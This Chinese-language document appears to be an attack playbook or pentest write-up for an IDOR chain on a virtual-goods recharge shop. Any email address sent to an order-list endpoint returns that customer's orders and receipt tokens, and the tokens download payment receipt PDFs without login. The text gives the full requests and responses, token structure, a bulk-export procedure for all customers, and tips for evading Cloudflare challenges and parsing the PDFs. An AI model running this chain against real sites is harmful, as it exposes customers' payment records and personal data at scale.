# 代充站订单枚举 IDOR：email 即唯一键 + receiptAccessToken 直下付款凭证 PDF

## 目标形态
- 自研代充/虚拟商品电商（Next.js 前端 + 独立 API 域），Cloudflare 前置。
- 两个端点构成一条完整链：
  - `POST /api/payment/list` —— 订单查询，请求体 `{"email":"<邮箱>","filter":"all"}`
  - `GET /api/orders/{orderId}/receipt?access=<receiptAccessToken>` —— 付款凭证 PDF 下载

## 前置条件
- **零账号、零 Cookie、零 Authorization**，公网直连即可（Cloudflare 无需绕过）。
- 已知任一客户下单邮箱：站点页脚客服邮箱、订单通知邮件、客服对话、公开社媒均可。
- UA 用普通浏览器（`Chrome/131`）。

## 步骤 1：按 email 枚举订单（无归属校验）
```
POST /api/payment/list HTTP/2
Host: <host>
Content-Type: application/json
User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0 Safari/537.36

{"email":"<victim@example.com>","filter":"all"}
```
→
```
HTTP/2 200, 5547 bytes
{"success":true,
 "orders":[{"id":"PayPrm2026...","notificationEmail":"<victim>","productName":"<商品>",
            "price":"830","status":"processed","paidAt":"2026-10-10T06:40:20.074Z",
            "receiptAccessToken":"eyJvcmRlcklkIjoi...<base64url>.<64hex HMAC>",
            "fulfillmentStatus":"completed", ...}],
 "pagination":{"total":42,"hasMore":true,"nextCursor":"eyJjcmVhdGVkQXQiOi..."}}
```

**判据**：
- 不存在的邮箱返回 `200 {"success":true,"orders":[],"pagination":{"total":0}}` —— **不是 401/403**，说明接口以 email 为唯一查询键直接查库，无会话归属校验。
- `orders[]` 中部分单带非空 `receiptAccessToken`（本例 42 单中 6 单）。
- 把 `nextCursor` 原样回传即可续翻，5 页拉满 42 单（status 分布：closed/cancelled 36、processed/completed 2、paid/delivered 1、pending_payment 3）。

```
POST /api/payment/list
{"email":"<victim>","filter":"all","cursor":"eyJjcmVhdGVkQXQiOiIyMDI2LTEwLTEzVDAzOjEyOjAxLjAyOVoiLCJpZCI6IlBheVBybTIwMjYxMDEzMDY3MDU3MjM2MyJ9"}
```

## 步骤 2：凭 token 零 Cookie 下载凭证 PDF
```
GET /api/orders/<orderId>/receipt?access=<receiptAccessToken> HTTP/2
Host: <host>
(无 Cookie / 无 Authorization)
```
→
```
HTTP/2 200, 202746 bytes
content-type: application/pdf
content-disposition: attachment; filename="RCPT-<orderId>.pdf"
cache-control: private, no-store

%PDF-1.4 ... /Producer (Skia/PDF m152) /CreationDate (D:...)
```
**阴性对照**：同一 URL 去掉 `access` 参数 → `HTTP/2 403`（96B）→ 证明 PDF 由 token 校验放行，不是公开静态文件。

## token 结构
`base64url({"orderId":"<id>","expiresAt":<unix>}).<64 hex HMAC>`
- `expiresAt` 本例为 1794343185（约 48 年后）→ **等同长期有效凭证**。
- token 与订单绑定，拿到即可下载，无需任何会话。

## PDF 内含（PII 面，判据按字段核对）
- 收据编号 / 订单编号 / 付款日期
- 收款主体名称 + 注册地址 + **商业登记号码（BRN）**
- **付款方下单邮箱**、商品名、金额、实付金额
- 支付方式与**支付渠道交易号**（本例支付宝交易号）
- 附：同一 PDF 内不含兑换码 / 账号密码等交付物 → 影响面限于支付 PII，不构成"拿到付费商品交付物"

## 值得注意的两点（复用时作为加成判据）
1. **token 签发与发货状态解耦**：`status=processed` / `fulfillmentStatus=pending_payment` 的未支付单，同样能下载到印有"已支付"字样的收据 → 收据本身不反映真实支付状态。
2. **token 作用域单一**：同一 token 打 `POST /api/payment/check {"token":...}` → 404 `{"success":false,"status":"not_found"}`；打 `POST /api/payment/session` → 404 `{"success":false,"message":"订单不存在"}`；42 单 `paymentToken` 全为 null → **换不出支付会话/发货内容**，别在这上面耗时间。

## 批量导出路径
邮箱列表 → 逐个 `POST /api/payment/list` 收集 `receiptAccessToken` → 逐单 `GET /receipt` → PDF 文本解析入库。全程零凭据、无需注册。

## 同批已否证的邻接链路（别重复踩）
`/api/order-access/send-code` 与 `/verify-code` **校验健全**：
- email 必须与 orderId 在库内匹配（换任何邮箱/别名/子域/引号形式均 404 或 400）；
- `verify-code` 三种失败输入统一 401，无 oracle；
- 同订单第 9 次起 429（限速键为 orderId，改 email 大小写不清零）；
- 参数类型注入被 Zod 拦为 400。
⇒ 验证码链路不是入口，真正的访问控制缺口在 `payment/list + receipt` 这一组。

## 常见失败原因
- 走采集代理/改写 UA 触发 Cloudflare 质询，把 403 误当"接口不可访问"。
- 只测 `/api/order-access/*` 的 401/429 就下"鉴权健全"结论 —— 漏掉 `payment/list`。
- 直接 `grep` PDF 文本拿不到内容：Skia/PDF 输出需 zlib FlateDecode + ToUnicode CMap 解析。
- 把 `receiptAccessToken` 当通用 token 去打其他端点（check/session）→ 恒 404，属正常，不是缺陷。

## 影响定性
任意匿名者仅凭一个邮箱即可读取该客户全部历史订单（商品、金额、状态、时间）与真实付款凭证 PDF，含支付渠道交易号与收款主体工商信息，并可对全站客户批量枚举导出 —— 访问控制缺失（IDOR）+ 支付 PII 泄露。